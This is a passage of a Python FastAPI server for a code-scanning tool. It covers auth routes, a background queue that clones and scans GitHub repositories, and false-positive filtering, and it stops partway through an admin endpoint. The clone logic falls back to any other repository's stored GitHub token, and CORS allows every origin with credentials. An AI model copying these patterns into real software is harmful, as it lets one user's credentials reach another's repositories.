"""
OWASPGuard — Unified FastAPI Server

Serves:
  - Auth endpoints (signup / login / me)
  - Scan endpoints (local + GitHub)
  - Vulnerability endpoints (list / detail / ignore)
  - Analytics + Audit log
  - Frontend static files
  - PDF report generation
"""
import asyncio
import hmac
import json
import logging
import os
import shutil
import tempfile
import threading
from pathlib import Path
from datetime import datetime, timezone, timedelta
from typing import Any, Dict, List, Literal, Optional
from contextlib import asynccontextmanager

import sys
from fastapi import BackgroundTasks, FastAPI, HTTPException, Header, Depends, Query, Response
from fastapi.middleware.cors import CORSMiddleware
from fastapi.staticfiles import StaticFiles
from fastapi.responses import FileResponse, StreamingResponse
from pydantic import BaseModel, Field
from sqlalchemy.orm import Session

log = logging.getLogger(__name__)

# ── Path bootstrap ───────────────────────────────────────────────────────────
# server.py lives at  <inner>/api/server.py
# <inner> = OWASPGuard/OWASPGuard/   (contains core/, api/, scanners/, …)
# <outer> = OWASPGuard/              (contains OWASPGuard/ as a package)
_api_dir    = Path(__file__).resolve().parent          # …/OWASPGuard/api
_inner_dir  = _api_dir.parent                          # …/OWASPGuard  ← SOURCE ROOT
_outer_dir  = _inner_dir.parent                        # …             ← PACKAGE ROOT
for _p in [str(_inner_dir), str(_outer_dir)]:
    if _p not in sys.path:
        sys.path.insert(0, _p)

# Lazy load heavy modules to avoid startup crashes on memory-constrained systems
_scan_service = None
_fp_engine_available = None

def _get_scan_service():
    global _scan_service
    if _scan_service is None:
        from core.scan_service import run_scan as _run_scan
        _scan_service = _run_scan
    return _scan_service

def run_scan_service(*args, **kwargs):
    """Lazy-loaded wrapper for scan service."""
    return _get_scan_service()(*args, **kwargs)

def _get_fp_engine():
    """Lazy load FP engine to avoid startup memory issues."""
    global _fp_engine_available
    if _fp_engine_available is not None:
        return _fp_engine_available
    try:
        from core.fp_feedback_engine import (
            record_fp_feedback as _record_fp_feedback,
            check_fp_pattern as _check_fp_pattern,
            get_fp_metrics as _get_fp_metrics,
            compute_fingerprint as _compute_fingerprint,
            trigger_retrain_if_needed as _trigger_retrain,
            start_gnn_continuous_trainer as _start_gnn,
        )
        _fp_engine_available = {
            'available': True,
            'record': _record_fp_feedback,
            'check': _check_fp_pattern,
            'metrics': _get_fp_metrics,
            'fingerprint': _compute_fingerprint,
            'retrain': _trigger_retrain,
            'start_gnn': _start_gnn,
        }
    except Exception as _e:
        log.warning("[API] FP engine will load on first use: %s", _e)
        _fp_engine_available = {'available': False}
    return _fp_engine_available

_FP_ENGINE_AVAILABLE = False  # Will be set after first lazy load

def record_fp_feedback(*a, **kw):
    engine = _get_fp_engine()
    if engine.get('available'):
        return engine['record'](*a, **kw)

def check_fp_pattern(*a, **kw):
    engine = _get_fp_engine()
    if engine.get('available'):
        return engine['check'](*a, **kw)
    return False, 0.0

def get_fp_metrics(*a, **kw):
    engine = _get_fp_engine()
    if engine.get('available'):
        return engine['metrics'](*a, **kw)
    return {}

def compute_fingerprint(*a, **kw):
    engine = _get_fp_engine()
    if engine.get('available'):
        return engine['fingerprint'](*a, **kw)
    return ""

def trigger_retrain_if_needed(*a, **kw):
    engine = _get_fp_engine()
    if engine.get('available'):
        return engine['retrain'](*a, **kw)

def start_gnn_continuous_trainer():
    engine = _get_fp_engine()
    if engine.get('available'):
        return engine['start_gnn']()
from reporting.pdf_report import PDFReportGenerator  # noqa: E402

from OWASPGuard.api.db import (  # noqa: E402
    init_db, get_db, User, UserRole,
    Repository, Scan, Finding, VulnerabilityEvent,
    VulnStatus, EventType, IgnoreCategory, scan_findings, user_repo_access,
    FPFeedback, FPPattern, FPRetrainRun,
)
from OWASPGuard.api.auth import (  # noqa: E402
    SignupRequest, LoginRequest, TokenResponse,
    do_signup, do_login,
    get_current_user, require_admin, require_developer_or_admin,
)

try:
    import git
    GIT_AVAILABLE = True
except ImportError:
    GIT_AVAILABLE = False


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _make_json_safe(obj: Any) -> Any:
    if isinstance(obj, dict):
        return {k: _make_json_safe(v) for k, v in obj.items()}
    if isinstance(obj, (list, tuple)):
        return [_make_json_safe(v) for v in obj]
    if isinstance(obj, set):
        return [_make_json_safe(v) for v in obj]
    if isinstance(obj, Path):
        return str(obj)
    if isinstance(obj, bytes):
        return obj.decode("utf-8", errors="replace")
    if hasattr(obj, "value"):
        return obj.value
    try:
        json.dumps(obj)
        return obj
    except (TypeError, ValueError):
        return str(obj)


def _normalize_github_url(url: str) -> str:
    url = url.strip()

    # --- De-duplicate nested github.com/ prefixes --------------------------------
    # Handles malformed URLs like https://github.com/https://github.com/owner/repo
    # that arise when repo.url was built from a repo.name that already contained
    # the full URL (e.g. f"https://github.com/{name}.git" where name = full URL).
    if url.startswith("https://github.com/"):
        path = url[len("https://github.com/"):].strip("/")
        # If the path itself still contains "github.com/", peel it off
        while "github.com/" in path:
            idx = path.find("github.com/")
            path = path[idx + len("github.com/"):].strip("/")
        parts = path.split("/")
        if len(parts) >= 2:
            owner, repo = parts[0], parts[1]
            repo = repo[:-4] if repo.endswith(".git") else repo
            # Sanity: owner/repo must not look like a protocol token
            if owner and repo and ":" not in owner:
                return f"https://github.com/{owner}/{repo}.git"
        return url  # Can't normalize — return as-is

    if url.startswith("github.com/"):
        path = url[len("github.com/"):].strip("/")
        parts = path.split("/")
        if len(parts) >= 2:
            owner, repo = parts[0], parts[1]
            repo = repo[:-4] if repo.endswith(".git") else repo
            return f"https://github.com/{owner}/{repo}.git"
        return f"https://{url.rstrip('/')}"

    if url.startswith("git@github.com:"):
        user_repo = url.replace("git@github.com:", "").strip("/")
        if user_repo.endswith(".git"):
            user_repo = user_repo[:-4]
        owner, repo = user_repo.split("/", 1)
        return f"https://github.com/{owner}/{repo}.git"

    return url


def _inject_token_into_url(clone_url: str, token: str, force_x_access_token: bool = False) -> str:
    if token and clone_url.startswith("https://github.com/"):
        repo_path = clone_url[len("https://github.com/"):]
        if force_x_access_token or token.startswith(("github_pat_", "ghp_", "gho_", "ghu_", "ghr_", "ghs_")):
            return f"https://x-access-token:{token}@github.com/{repo_path}"
        return f"https://{token}@github.com/{repo_path}"
    return clone_url


# ---------------------------------------------------------------------------
# Pydantic
# ---------------------------------------------------------------------------

class ScanRequest(BaseModel):
    project_path: str = Field(..., description="Path to project to scan")
    languages: List[str] = Field(default_factory=lambda: ["python", "javascript"])
    max_workers: int = Field(default=4, ge=1, le=32)
    use_online_cve: bool = Field(default=True)
    components: Optional[List[Literal["sast", "sca", "secrets", "cicd", "iac", "gnn"]]] = Field(
        default=None,
        min_length=1,
        description="Scanner components to run; omitted runs the full pipeline",
    )

class ScanGitHubRequest(BaseModel):
    repo_url: str = Field(..., description="GitHub repository URL")
    github_token: Optional[str] = Field(default=None)
    branch: Optional[str] = Field(default=None)
    scan_all_branches: bool = Field(default=False, description="Scan all remote branches")
    languages: List[str] = Field(default_factory=lambda: ["python", "javascript"])
    max_workers: int = Field(default=4, ge=1, le=32)
    use_online_cve: bool = Field(default=True)
    components: Optional[List[Literal["sast", "sca", "secrets", "cicd", "iac", "gnn"]]] = Field(
        default=None,
        min_length=1,
        description="Scanner components to run; omitted runs the full pipeline",
    )

class PdfReportRequest(BaseModel):
    results: Dict[str, Any] = Field(...)


# ---------------------------------------------------------------------------
# App
# ---------------------------------------------------------------------------

# ---------------------------------------------------------------------------
# FP filter: exclude (1) AI-confirmed FPs >60% conf, (2) unverified low-ML findings
# ---------------------------------------------------------------------------
_FP_FILTER_THRESHOLD = 0.60
# Minimum ML confidence for UNVERIFIED SAST findings to appear in the dashboard.
# Set very low (0.05) — ML scores near 0.0 from the scanner are not well-calibrated
# and filtering at 0.40 silently drops hundreds of real findings.
# SCA, IaC, and Secrets findings are always exempt (they don't use the ML scorer).
_ML_MIN_CONFIDENCE = 0.05

def _fp_base_query(db: Session):
    """Base query for findings EXCLUDING confirmed false positives, FIXED, and IGNORED.

    Rules:
    1. Only OPEN findings.
    2. Exclude AI-confirmed FALSE_POSITIVE with confidence > 60%.
    3. For SAST findings with an ML score: exclude only if ml_confidence < 0.05
       (near-zero confidence = likely noise). SCA/IaC/Secrets are always included.
    """
    from sqlalchemy import or_, and_

    return db.query(Finding).filter(
        # Rule 1: only OPEN findings
        Finding.status == VulnStatus.OPEN,
    ).filter(
        # Rule 2: exclude AI-confirmed FPs above threshold
        or_(
            Finding.ai_verdict != "FALSE_POSITIVE",
            Finding.ai_verdict.is_(None),
            and_(
                Finding.ai_verdict == "FALSE_POSITIVE",
                or_(
                    Finding.ai_confidence.is_(None),
                    Finding.ai_confidence <= _FP_FILTER_THRESHOLD,
                )
            )
        )
    ).filter(
        # Rule 3: ML confidence filter — only applied to SAST findings
        # SCA/IaC/Secrets/Config don't produce meaningful ml_confidence values → always include
        or_(
            Finding.ai_verdict.isnot(None),          # has AI verdict → keep (rule 2 handles FPs)
            Finding.ml_confidence.is_(None),           # no ML score → keep (SCA, IaC, etc.)
            Finding.ml_confidence == 0.0,              # score of exactly 0 = not scored → keep
            Finding.ml_confidence >= _ML_MIN_CONFIDENCE,  # decent ML score → keep
            Finding.scan_type.in_(["SCA", "IAC", "SECRETS", "CONFIG", "CICD"]),  # exempt scan types
        )
    )


# ---------------------------------------------------------------------------
# Retroactive classification: classify unverified findings on startup
# ---------------------------------------------------------------------------
_retro_classify_done = False

def _retroactive_classify():
    """Classify all unverified findings in the DB using heuristic rules.
    
    Runs ONCE on server startup to ensure every finding has a verdict.
    """
    global _retro_classify_done
    if _retro_classify_done:
        return
    _retro_classify_done = True
    
    try:
        from core.ollama_verifier import _heuristic_classify
    except ImportError:
        print("[!] Heuristic classifier not available")
        return
    
    from OWASPGuard.api.db import SessionLocal
    
    db = SessionLocal()
    try:
        from sqlalchemy import or_
        unverified = db.query(Finding).filter(
            or_(Finding.ai_verdict.is_(None), Finding.verification_status.is_(None))
        ).all()
        if not unverified:
            print("[*] All findings already have AI verdicts")
            return
        
        print(f"[*] Retroactively classifying {len(unverified)} unverified findings...")
        tp = fp = unc = 0
        for f in unverified:
            finding_dict = {
                "line_content": f.code_snippet or "",
                "code_snippet": f.code_snippet or "",
                "file_path": f.file_path or "",
                "type": f.vuln_type or "",
                "vuln_type": f.vuln_type or "",
                "description": f.description or "",
                "severity": f.severity or "MEDIUM",
                "ml_confidence": f.ml_confidence,
                "scan_type": f.scan_type or "",
                "rule_id": f.rule_id or "",
                "package": f.package or "",
                "cve_id": getattr(f, 'cve_id', '') or "",
                "version": f.version or "",
            }
            result = _heuristic_classify(finding_dict)
            f.ai_verdict = result["verdict"]
            f.ai_confidence = result["confidence"]
            f.ai_reasoning = result["reasoning"]
            f.verification_status = "HEURISTIC"
            if result["verdict"] == "TRUE_POSITIVE":
                tp += 1
            elif result["verdict"] == "FALSE_POSITIVE":
                fp += 1
            else:
                unc += 1
        
        db.commit()
        print(f"[+] Retroactive classification complete — TP: {tp} | FP: {fp} | UNCERTAIN: {unc}")
    except Exception as exc:
        db.rollback()
        print(f"[!] Retroactive classification error: {exc}")
    finally:
        db.close()


# ---------------------------------------------------------------------------
# FIFO Scan Queue Worker  (Feature 1 — replaces _auto_scan_worker)
# ---------------------------------------------------------------------------
# Design:
#   _enqueue_thread  — wakes every ENQUEUE_POLL_S seconds, finds repos whose
#                       last_scan is None or older than repo.scan_interval,
#                       and inserts a PENDING ScanQueueEntry (if not already
#                       PENDING/RUNNING for that repo).
#   _process_thread  — pops the oldest PENDING entry (priority DESC,
#                       enqueued_at ASC), marks it RUNNING, clones, checks
#                       HEAD commit — skips if unchanged, otherwise scans
#                       and persists. On failure: re-enqueues up to max_retries.
#
# This guarantees exactly-8-hour intervals per repo while running scans
# concurrently with the enqueuer.
# ---------------------------------------------------------------------------

_queue_stop = threading.Event()
_ENQUEUE_POLL_S = 300          # check for due repos every 5 minutes

try:
    from api.db import ScanQueueEntry, ScanQueueStatus
except ImportError:
    from db import ScanQueueEntry, ScanQueueStatus


def _get_head_commit(repo_path: str) -> str | None:
    """Return HEAD commit SHA for a cloned git repo, or None on error."""
    try:
        gr = git.Repo(repo_path)
        return gr.head.commit.hexsha
    except Exception:
        return None


def _enqueue_due_repos():
    """
    Insert PENDING queue entries for every repo that is due for a scan.
    Due = last_scan is None OR (now - last_scan) >= repo.scan_interval seconds.
    Skips repos that already have a PENDING or RUNNING entry.
    """
    import time as _t
    _t.sleep(15)   # let the server fully boot
    log.info("[ScanQueue] Enqueuer started")

    while not _queue_stop.is_set():
        try:
            db = next(get_db())
            try:
                now = datetime.now(timezone.utc)
                repos = db.query(Repository).all()

                # Repos already in queue (PENDING or RUNNING) — don't re-enqueue
                active_repo_ids = {
                    row.repo_id
                    for row in db.query(ScanQueueEntry.repo_id).filter(
                        ScanQueueEntry.status.in_([
                            ScanQueueStatus.PENDING,
                            ScanQueueStatus.RUNNING,
                        ])
                    ).all()
                }

                # Repos whose last 3 queue entries ALL failed within the past 24h
                # are considered "permanently broken" and skipped to prevent
                # the queue from refilling with hopeless retries.
                _24H_AGO = now - timedelta(hours=24)
                from sqlalchemy import func as _func
                perm_failed_repo_ids: set = set()
                try:
                    recent_fail_counts = (
                        db.query(
                            ScanQueueEntry.repo_id,
                            _func.count(ScanQueueEntry.id).label("cnt"),
                        )
                        .filter(
                            ScanQueueEntry.status == ScanQueueStatus.FAILED,
                            ScanQueueEntry.finished_at >= _24H_AGO,
                        )
                        .group_by(ScanQueueEntry.repo_id)
                        .having(_func.count(ScanQueueEntry.id) >= 3)
                        .all()
                    )
                    perm_failed_repo_ids = {row.repo_id for row in recent_fail_counts}
                except Exception:
                    pass

                enqueued = 0
                for repo in repos:
                    if repo.id in active_repo_ids:
                        continue
                    if repo.id in perm_failed_repo_ids:
                        # Skip repos that keep failing — they're likely deleted/private/invalid.
                        # They'll be retried after 24 hours naturally when the window slides.
                        continue
                    if not repo.url or "github.com" not in (repo.url or ""):
                        continue

                    interval = repo.scan_interval or 28800
                    if repo.last_scan is None:
                        due = True
                    else:
                        last = repo.last_scan
                        if last.tzinfo is None:
                            last = last.replace(tzinfo=timezone.utc)
                        elapsed = (now - last).total_seconds()
                        due = elapsed >= interval

                    if due:
                        entry = ScanQueueEntry(
                            repo_id      = repo.id,
                            status       = ScanQueueStatus.PENDING,
                            priority     = 0,
                            enqueued_at  = now,
                            triggered_by = "scheduler",
                        )
                        db.add(entry)
                        enqueued += 1

                if enqueued:
                    db.commit()
                    log.info("[ScanQueue] Enqueued %d repo(s) for scanning", enqueued)
            finally:
                db.close()
        except Exception as exc:
            log.exception("[ScanQueue] Enqueuer error: %s", exc)

        _queue_stop.wait(_ENQUEUE_POLL_S)

    log.info("[ScanQueue] Enqueuer stopped")


def _process_queue():
    """
    Pops PENDING entries one at a time (priority DESC, enqueued_at ASC),
    clones, compares HEAD commit, scans, persists. Retries on failure.
    """
    import time as _t
    _t.sleep(20)   # slightly after the enqueuer
    log.info("[ScanQueue] Processor started")

    while not _queue_stop.is_set():
        entry = None
        db = None
        try:
            db = next(get_db())

            # Pop the head of the FIFO queue.
            # NOTE: with_for_update(skip_locked=True) is NOT supported by SQLite —
            # omitted here since the processor is a single thread.
            now_utc = datetime.now(timezone.utc)
            entry = (
                db.query(ScanQueueEntry)
                .filter(ScanQueueEntry.status == ScanQueueStatus.PENDING)
                .filter(
                    # Honour retry backoff: skip entries whose next_retry_at is in the future.
                    # Guard with hasattr in case the column hasn't been migrated yet.
                    *(
                        [
                            (ScanQueueEntry.next_retry_at == None) |
                            (ScanQueueEntry.next_retry_at <= now_utc)
                        ]
                        if hasattr(ScanQueueEntry, 'next_retry_at')
                        else []
                    )
                )
                .order_by(
                    ScanQueueEntry.priority.desc(),   # urgent first
                    ScanQueueEntry.enqueued_at.asc(), # then FIFO
                )
                .first()
            )

            if entry is None:
                db.close()
                _queue_stop.wait(15)   # nothing to do, check again in 15s
                continue

            # Mark RUNNING
            now = datetime.now(timezone.utc)
            entry.status     = ScanQueueStatus.RUNNING
            entry.started_at = now
            db.commit()

            repo_id = entry.repo_id
            entry_id = entry.id
            db.close()
            db = None

            # Re-fetch repo with fresh session (avoid stale cache)
            db2 = next(get_db())
            try:
                repo = db2.query(Repository).filter(Repository.id == repo_id).first()
                if not repo:
                    _mark_entry(entry_id, ScanQueueStatus.FAILED, "Repo deleted", db2)
                    continue

                clone_url = _normalize_github_url(repo.url or repo.name)

                # Validate URL
                try:
                    path_part = clone_url.replace("https://github.com/", "").rstrip(".git").strip("/")
                    owner, repo_name_part = path_part.split("/", 1)
                    if ":" in owner or not owner or not repo_name_part:
                        raise ValueError("malformed")
                except Exception:
                    _mark_entry(entry_id, ScanQueueStatus.FAILED, f"Malformed URL: {clone_url}", db2)
                    continue

                log.info("[ScanQueue] Processing entry #%d — repo=%s", entry_id, repo.name)

                # ── Token resolution ─────────────────────────────────────────
                # 1. Use the per-repo token stored at registration time.
                # 2. Fall back to ANY token stored on another repo (same org
                #    tokens are reusable within an org for private repos).
                # 3. Fall back to GITHUB_TOKEN env-var as last resort.
                repo_token = repo.github_token or None
                if not repo_token:
                    try:
                        fallback = (
                            db2.query(Repository.github_token)
                            .filter(
                                Repository.github_token.isnot(None),
                                Repository.github_token != "",
                            )
                            .first()
                        )
                        if fallback:
                            repo_token = fallback[0]
                    except Exception:
                        pass
                if not repo_token:
                    import os as _os
                    repo_token = _os.environ.get("GITHUB_TOKEN") or None

                auth_url = _inject_token_into_url(clone_url, repo_token) if repo_token else clone_url

                temp_dir = tempfile.mkdtemp(prefix="owaspguard_q_")
                scan_start = _t.time()
                try:
                    if not GIT_AVAILABLE:
                        _mark_entry(entry_id, ScanQueueStatus.FAILED, "GitPython not available", db2)
                        continue

                    try:
                        # Use subprocess with a hard 120-second timeout so a
                        # stalled clone can never block the processor thread.
                        # temp_dir is created by mkdtemp (exists but empty),
                        # git clone requires the target to not exist OR be empty.
                        import subprocess as _sp
                        clone_cmd = [
                            "git", "clone", "-v", "--depth=1",
                            "--", auth_url, temp_dir,
                        ]
                        _result = _sp.run(
                            clone_cmd,
                            capture_output=True,
                            timeout=120,
                        )
                        if _result.returncode != 0:
                            stderr_txt = _result.stderr.decode("utf-8", errors="replace").strip()
                            # Log the full stderr for diagnosis
                            log.warning(
                                "[ScanQueue] git stderr for %s:\n%s",
                                repo.name, stderr_txt[:500],
                            )
                            raise RuntimeError(
                                f"git clone exit {_result.returncode}: {stderr_txt[:300]}"
                            )
                        git_repo = git.Repo(temp_dir)
                    except Exception as clone_exc:
                        err = str(clone_exc)[:400]
                        err_lower = err.lower()
                        log.warning("[ScanQueue] Clone failed for %s: %s", repo.name, err[:200])
                        if repo_token and not auth_url.startswith("https://x-access-token:") and any(
                            keyword in err_lower for keyword in ["write access", "authentication", "access denied", "403", "401"]
                        ):
                            alt_auth_url = _inject_token_into_url(clone_url, repo_token, force_x_access_token=True)
                            log.info("[ScanQueue] Retrying clone with x-access-token auth for %s", repo.name)
                            try:
                                clone_cmd = [
                                    "git", "clone", "-v", "--depth=1",
                                    "--", alt_auth_url, temp_dir,
                                ]
                                _result = _sp.run(
                                    clone_cmd,
                                    capture_output=True,
                                    timeout=120,
                                )
                                if _result.returncode == 0:
                                    git_repo = git.Repo(temp_dir)
                                else:
                                    stderr_txt = _result.stderr.decode("utf-8", errors="replace").strip()
                                    raise RuntimeError(
                                        f"git clone exit {_result.returncode}: {stderr_txt[:300]}"
                                    )
                            except Exception as retry_exc:
                                err = str(retry_exc)[:400]
                                log.warning("[ScanQueue] Retry clone failed for %s: %s", repo.name, err[:200])
                                raise

                        # Permanently fail ONLY repos that definitively don't exist
                        # or are genuinely inaccessible forever.
                        # Auth failures (403, token expired) are RETRYABLE — the
                        # token might be refreshed or the admin may fix permissions.
                        # Be conservative: only "Repository not found" from GitHub
                        # (meaning the repo was deleted/renamed) warrants no retry.
                        _PERM_FAIL_SIGNALS = [
                            "remote: repository not found",       # GitHub: repo deleted/renamed
                            "remote: the project you were looking for",  # GitLab equivalent
                            "repository not found",               # explicit not-found
                        ]
                        is_permanent = any(sig in err_lower for sig in _PERM_FAIL_SIGNALS)
                        if is_permanent:
                            log.warning(
                                "[ScanQueue] Permanent failure for %s — repo not found, marking FAILED: %s",
                                repo.name, err[:120],
                            )
                            _mark_entry(entry_id, ScanQueueStatus.FAILED, err, db2)
                        else:
                            _retry_or_fail(entry_id, err, db2)
                        continue

                    # Commit-hash dedup: skip if HEAD hasn't changed
                    head_sha = _get_head_commit(temp_dir)
                    last_commit = repo.last_scanned_commit
                    if head_sha and head_sha == last_commit:
                        log.info(
                            "[ScanQueue] %s — no new commits (%s…), skipping scan",
                            repo.name, head_sha[:12]
                        )
                        _mark_entry(
                            entry_id, ScanQueueStatus.SKIPPED,
                            f"No new commits since {head_sha[:12]}",
                            db2,
                            commit_hash=head_sha,
                            duration_s=_t.time() - scan_start,
                        )
                        # Still update last_scan so interval resets
                        repo.last_scan = datetime.now(timezone.utc)
                        db2.commit()
                        continue

                    # Get all remote branches for full coverage
                    try:
                        remote_refs = git_repo.remote().refs
                        branches = [r.remote_head for r in remote_refs if r.remote_head != "HEAD"]
                    except Exception:
                        branches = []
                    if not branches:
                        branches = ["HEAD"]

                    log.info("[ScanQueue] %s — %d branches, HEAD=%s…",
                             repo.name, len(branches), (head_sha or "?")[:12])

                    all_findings, all_stats, branches_scanned = [], {}, []

                    for branch_name in branches:
                        if _queue_stop.is_set():
                            break
                        if branch_name not in ("HEAD", "default"):
                            try:
                                git_repo.git.checkout(f"origin/{branch_name}", force=True)
                            except Exception as co_exc:
                                log.warning("[ScanQueue] checkout %s: %s", branch_name, co_exc)
                                continue

                        try:
                            results = run_scan_service(
                                project_path=temp_dir,
                                languages=["python", "javascript"],
                                max_workers=2,           # conservative — save resources
                                use_online_cve=True,
                            )
                        except Exception as scan_exc:
                            log.warning("[ScanQueue] Scan failed %s/%s: %s", repo.name, branch_name, scan_exc)
                            continue

                        branch_safe = _make_json_safe(results)
                        for f in branch_safe.get("findings", []):
                            f["branch"] = branch_name
                        all_findings.extend(branch_safe.get("findings", []))
                        branches_scanned.append(branch_name)
                        for k, v in branch_safe.get("stats", {}).items():
                            if isinstance(v, (int, float)):
                                all_stats[k] = all_stats.get(k, 0) + v
                            elif k not in all_stats:
                                all_stats[k] = v

                    duration_s = _t.time() - scan_start
                    all_stats.update({
                        "repo_url": clone_url,
                        "source": "github",
                        "branch": ", ".join(branches_scanned),
                        "branches_scanned": branches_scanned,
                        "auto_scan": True,
                        "queue_entry_id": entry_id,
                    })

                    # Persist
                    try:
                        scan_db = next(get_db())
                        scan_id = _persist_scan_findings(
                            all_findings, "github", clone_url, all_stats, scan_db,
                            scan_dir=temp_dir,
                        )
                        # Update commit hash + last_scan on repo
                        fresh_repo = scan_db.query(Repository).filter(Repository.id == repo_id).first()
                        if fresh_repo and head_sha:
                            fresh_repo.last_scanned_commit = head_sha
                        scan_db.commit()
                        scan_db.close()

                        _mark_entry(
                            entry_id, ScanQueueStatus.DONE, None, db2,
                            commit_hash=head_sha, duration_s=duration_s, scan_id=scan_id,
                        )
                        log.info(
                            "[ScanQueue] #%d DONE — %s: %d findings, %.1fs, branches=%s",
                            entry_id, repo.name, len(all_findings), duration_s, branches_scanned,
                        )
                    except Exception as persist_exc:
                        err = str(persist_exc)[:300]
                        log.warning("[ScanQueue] Persist failed for %s: %s", repo.name, err)
                        _retry_or_fail(entry_id, err, db2)

                finally:
                    shutil.rmtree(temp_dir, ignore_errors=True)

            finally:
                db2.close()
                db2 = None

        except Exception as exc:
            log.exception("[ScanQueue] Processor error: %s", exc)
            if entry and db:
                try:
                    _retry_or_fail(entry.id, str(exc)[:300], db)
                except Exception:
                    pass
        finally:
            if db:
                try:
                    db.close()
                except Exception:
                    pass

        # Brief pause between queue items
        _queue_stop.wait(3)

    log.info("[ScanQueue] Processor stopped")


def _mark_entry(entry_id, status, error, db,
                commit_hash=None, duration_s=None, scan_id=None):
    """Update a queue entry status in the given DB session."""
    try:
        e = db.query(ScanQueueEntry).filter(ScanQueueEntry.id == entry_id).first()
        if e:
            e.status       = status
            e.finished_at  = datetime.now(timezone.utc)
            e.last_error   = error
            if commit_hash is not None:
                e.commit_hash  = commit_hash
            if duration_s is not None:
                e.scan_duration_s = duration_s
            if scan_id is not None:
                e.scan_id = scan_id
            db.commit()
    except Exception as exc:
        log.warning("[ScanQueue] _mark_entry failed: %s", exc)
        try:
            db.rollback()
        except Exception:
            pass


_RETRY_BACKOFF_S = [60, 300, 900]   # 1m, 5m, 15m between retries

def _retry_or_fail(entry_id, error, db):
    """
    Increment retry_count. Re-enqueue as PENDING with a backoff delay if retries
    remain, else mark FAILED. Backoff prevents entry from being immediately
    re-picked-up so it remains visible in the queue UI.
    """
    try:
        e = db.query(ScanQueueEntry).filter(ScanQueueEntry.id == entry_id).first()
        if not e:
            return
        e.retry_count += 1
        e.last_error   = error
        if e.retry_count >= e.max_retries:
            e.status      = ScanQueueStatus.FAILED
            e.finished_at = datetime.now(timezone.utc)
            e.next_retry_at = None
            log.warning("[ScanQueue] Entry #%d FAILED after %d retries: %s",
                        entry_id, e.retry_count, error[:80])
        else:
            # Re-enqueue with backoff so UI can see it as PENDING
            backoff_s = _RETRY_BACKOFF_S[min(e.retry_count - 1, len(_RETRY_BACKOFF_S) - 1)]
            e.status        = ScanQueueStatus.PENDING
            e.started_at    = None
            e.next_retry_at = datetime.now(timezone.utc) + timedelta(seconds=backoff_s)
            log.info("[ScanQueue] Entry #%d re-enqueued (attempt %d/%d, retry in %ds)",
                     entry_id, e.retry_count, e.max_retries, backoff_s)
        db.commit()
    except Exception as exc:
        log.warning("[ScanQueue] _retry_or_fail error: %s", exc)
        try:
            db.rollback()
        except Exception:
            pass


def _defer_gnn_training():
    """Defer GNN training to avoid startup memory issues."""
    import time
    time.sleep(10)  # Wait 10 seconds after server ready
    try:
        start_gnn_continuous_trainer()
        log.info("[API] GNN continuous training daemon started (deferred)")
    except Exception as _gnn_err:
        log.warning("[API] GNN daemon failed to start: %s", _gnn_err)

@asynccontextmanager
async def lifespan(app: FastAPI):
    init_db()
    log.info("[API] Database initialized, server ready")

    # ── Startup cleanup: reset any RUNNING entries left over from a previous
    # process that was killed/crashed. They will never complete, so reset them
    # to PENDING so the queue processor can retry them.
    try:
        _startup_db = next(get_db())
        try:
            stale = (
                _startup_db.query(ScanQueueEntry)
                .filter(ScanQueueEntry.status == ScanQueueStatus.RUNNING)
                .all()
            )
            if stale:
                for _e in stale:
                    _e.status     = ScanQueueStatus.PENDING
                    _e.started_at = None
                _startup_db.commit()
                log.warning(
                    "[API] Reset %d stale RUNNING queue entries to PENDING on startup",
                    len(stale),
                )
        finally:
            _startup_db.close()
    except Exception as _cleanup_err:
        log.warning("[API] Startup queue cleanup failed: %s", _cleanup_err)

    _queue_stop.clear()

    enqueue_thread = threading.Thread(
        target=_enqueue_due_repos, daemon=True, name="scan-enqueuer"
    )
    process_thread = threading.Thread(
        target=_process_queue, daemon=True, name="scan-processor"
    )
    enqueue_thread.start()
    process_thread.start()
    log.info("[API] Scan queue workers started (enqueuer + processor)")

    # Defer GNN training to avoid memory exhaustion during startup
    gnn_thread = threading.Thread(target=_defer_gnn_training, daemon=True, name="gnn-deferred")
    gnn_thread.start()

    yield

    _queue_stop.set()
    log.info("[API] Server stopped, scan queue signalled to stop")




app = FastAPI(
    title="OWASPGuard API",
    description="AI-Driven SAST/SCA scanning with auth, vulnerability lifecycle, and analytics.",
    version="2.0.0",
    lifespan=lifespan,
)

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Force no-cache on all /api/ responses so the browser never serves stale data
from starlette.middleware.base import BaseHTTPMiddleware
from starlette.requests import Request as StarletteRequest

class NoCacheAPIMiddleware(BaseHTTPMiddleware):
    async def dispatch(self, request: StarletteRequest, call_next):
        response = await call_next(request)
        if request.url.path.startswith("/api/"):
            response.headers["Cache-Control"] = "no-cache, no-store, must-revalidate"
            response.headers["Pragma"]        = "no-cache"
            response.headers["Expires"]       = "0"
        return response

app.add_middleware(NoCacheAPIMiddleware)


# ============================= AUTH ========================================

@app.post("/api/auth/signup", response_model=TokenResponse)
def api_signup(body: SignupRequest, db: Session = Depends(get_db)):
    return do_signup(body, db)

@app.post("/api/auth/login", response_model=TokenResponse)
def api_login(body: LoginRequest, db: Session = Depends(get_db)):
    return do_login(body, db)

@app.get("/api/auth/me")
def api_me(current_user: User = Depends(get_current_user)):
    return {
        "id": current_user.id,
        "username": current_user.username,
        "email": current_user.email,
        "role": current_user.role.value if current_user.role else "DEVELOPER",
        "created_at": current_user.created_at.isoformat() if current_user.created_at else None,
    }


# ============================= HEALTH / INFO ===============================

@app.get("/api/health")
async def health() -> dict:
    ollama_ok = False
    ollama_model = None
    try:
        from core.ollama_verifier import _ensure_ollama_running, _model_available
        ollama_ok = _ensure_ollama_running()
        if ollama_ok:
            ollama_model = "phi3:mini" if _model_available("phi3:mini") else None
    except Exception:
        pass
    return {"status": "ok", "ollama_available": ollama_ok, "ollama_model": ollama_model}


# ============================= ADMIN: MEMBER MANAGEMENT ====================

class ChangeRoleRequest(BaseModel):
    role: str

@app.get("/api/admin/users")
def admin_list_users(
    admin: User = Depends(require_admin),
    db: Session = Depends(get_db),
):
    users = db.query(User).order_by(User.created_at.desc()).all()
    result = []
    for u in users:
        # Get assigned repos for each user
        assigned = db.execute(
            user_repo_access.select().where(user_repo_access.c.user_id == u.id)
        ).fetchall()
        assigned_ids = [r.repo_id for r in assigned]
        result.append({
            "id": u.id,
            "username": u.username,
            "email": u.email,
            "role": u.role.value if u.role else "VIEWER",
            "created_at": u.created_at.isoformat() if u.created_at else None,
            "assigned_repo_ids": assigned_ids,
